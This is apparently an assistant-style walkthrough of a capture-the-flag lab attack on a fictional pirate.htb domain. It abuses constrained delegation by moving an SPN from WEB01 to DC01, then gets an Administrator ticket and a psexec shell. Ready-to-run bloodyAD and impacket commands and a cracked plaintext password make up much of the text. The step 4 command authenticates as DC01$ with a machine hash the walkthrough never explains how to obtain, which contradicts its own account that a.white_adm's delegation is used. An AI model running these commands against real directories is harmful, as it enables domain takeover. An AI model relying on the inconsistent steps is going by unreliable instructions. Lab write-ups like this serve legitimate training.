## **SPN Hijacking Attack - Full Breakdown**

This is an advanced attack that abuses **constrained delegation** to escalate from a service account to **Domain Admin**. Let me break it down step by step.

---

### **The Players:**

| Account | Role |
|---------|------|
| `a.white_adm` | Has constrained delegation to `HTTP/WEB01` |
| `WEB01$` | Originally has SPN `HTTP/WEB01.pirate.htb` |
| `DC01$` | Domain Controller (the target) |
| `Administrator` | Domain Admin (the goal) |

---

### **What is Constrained Delegation?**

```
a.white_adm is allowed to impersonate ANY user → BUT ONLY to HTTP/WEB01
```

Think of it like: "a.white_adm can pretend to be the CEO, but only when talking to the receptionist at WEB01."

---

### **The Problem (For Attacker):**

- `a.white_adm` can delegate to `HTTP/WEB01.pirate.htb`
- WEB01 is just a web server - not Domain Admin
- How do we turn "access to WEB01" into "Domain Admin"?

---

### **The Trick - SPN Hijacking:**

**SPN = Service Principal Name** = "Who provides what service"

```
Normal:
HTTP/WEB01.pirate.htb  →  Points to WEB01$  (web server)

After Hijack:
HTTP/WEB01.pirate.htb  →  Points to DC01$   (domain controller!)
```

---

### **Step-by-Step Explanation:**

#### **Step 1: Own a.white_adm**
```bash
# You already cracked the password from kerberoasting
bloodyAD -u a.white -p 'E2nvAOKSz5Xz2MJu' -d pirate.htb --host 10.129.244.95 set password a.white_adm 'NewPass123!@#'
```
Now you control `a.white_adm` account.

---

#### **Step 2: Remove SPN from WEB01**
```bash
bloodyAD remove object 'CN=WEB01,CN=Computers,DC=pirate,DC=htb' \
  --attribute servicePrincipalName --value 'HTTP/WEB01.pirate.htb'
```
WEB01 no longer advertises the HTTP service.

---

#### **Step 3: Add SPN to DC01**
```bash
bloodyAD add object 'CN=DC01,CN=Computers,DC=pirate,DC=htb' \
  --attribute servicePrincipalName --value 'HTTP/WEB01.pirate.htb'
```
DC01 now says "I provide HTTP/WEB01 service!"

---

#### **Step 4: Exploit the Delegation**
```bash
impacket-getST -spn 'HTTP/WEB01.pirate.htb' \
  -impersonate Administrator \
  -altservice 'cifs/DC01.pirate.htb' \
  -dc-ip 10.129.244.95 \
  pirate.htb/'DC01$' -hashes :<DC01_MACHINE_HASH>
```

**Here's the magic:**

1. `a.white_adm` has delegation rights to `HTTP/WEB01`
2. Since DC01 now owns that SPN, the delegation works **against DC01!**
3. `-impersonate Administrator` = "I want to be Domain Admin"
4. `-altservice 'cifs/DC01'` = "But give me a ticket for CIFS (file sharing) instead of HTTP"
5. You get a CIFS ticket for DC01 as **Administrator**!

---

#### **Step 5: Domain Admin Access**
```bash
export KRB5CCNAME=Administrator@cifs_DC01.pirate.htb@PIRATE.HTB.ccache
impacket-psexec -k -no-pass pirate.htb/Administrator@dc01.pirate
```

You now have a shell on DC01 as **Domain Admin**!

---

### **Visual Summary:**

```
Before Attack:
a.white_adm → can delegate to → HTTP/WEB01 (just a web server) = NOT Domain Admin

SPN Hijack:
Step 1: Remove HTTP/WEB01 from WEB01$
Step 2: Add HTTP/WEB01 to DC01$
Step 3: a.white_adm now delegates to HTTP/WEB01 which IS DC01!

After Attack:
a.white_adm → delegates to → HTTP/WEB01 (now on DC01) → Get CIFS/DC01 ticket as Administrator
```
